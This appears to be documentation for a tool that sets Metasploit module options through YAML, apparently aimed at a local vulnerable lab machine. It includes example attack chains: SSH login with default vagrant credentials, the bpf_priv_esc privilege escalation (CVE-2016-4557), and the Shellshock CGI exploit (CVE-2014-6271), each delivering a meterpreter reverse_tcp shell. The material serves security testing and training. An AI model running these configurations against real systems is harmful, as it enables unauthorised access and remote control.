## Synopsis
A configuration of option with Metasploit. 

## Parameters
### metasploit_module
|Parameter|Necessary|type|Description|
|:-------:|:-------:|:--:|:----------|
|module_type|yes|auxiliary<br>exploit<br>payload<br>post<br>encoder<br>nop|Type of mudle with Metasploit.<br> Please run `exploit` at the end.|
|module_name|yes||Name of module with Metasploit.|
|option|no||Configure of option for using module with Metasploit.|

### option
|Parameter|Necessary|type|Description|
|:-------:|:-------:|:--:|:----------|
|name|yes||Option of name.|
|var|yes||Value to set.|

## Note
[[Vulnerable environmental machine|About vulnerable environmental machine]]

## Example
~~~
# Case attack CVE-2016-4557
metasploit_module:
  - module_type: auxiliary
    module_name: auxiliary/scanner/ssh/ssh_login
    options:
      - name: RHOSTS
        var: 192.168.33.10
      - name: USERNAME
        var: vagrant
      - name: PASSWORD
        var: vagrant
  - module_type: exploit
    module_name: exploit/linux/local/bpf_priv_esc
    options:
      - name: VERBOSE
        var: true
      - name: SESSION
        var: 1
      - name: PAYLOAD
        var: linux/x64/meterpreter/reverse_tcp

# Case attack CVE-2014-6271
metasploit_module:
  - module_type: exploit
    module_name: exploit/multi/http/apache_mod_cgi_bash_env_exec
    options:
      - name: RHOST
        var: 192.168.33.10
      - name: TARGETURI
        var: http://192.168.33.10/cgi-bin/test.cgi
      - name: PAYLOAD
        var: linux/x86/meterpreter/reverse_tcp
~~~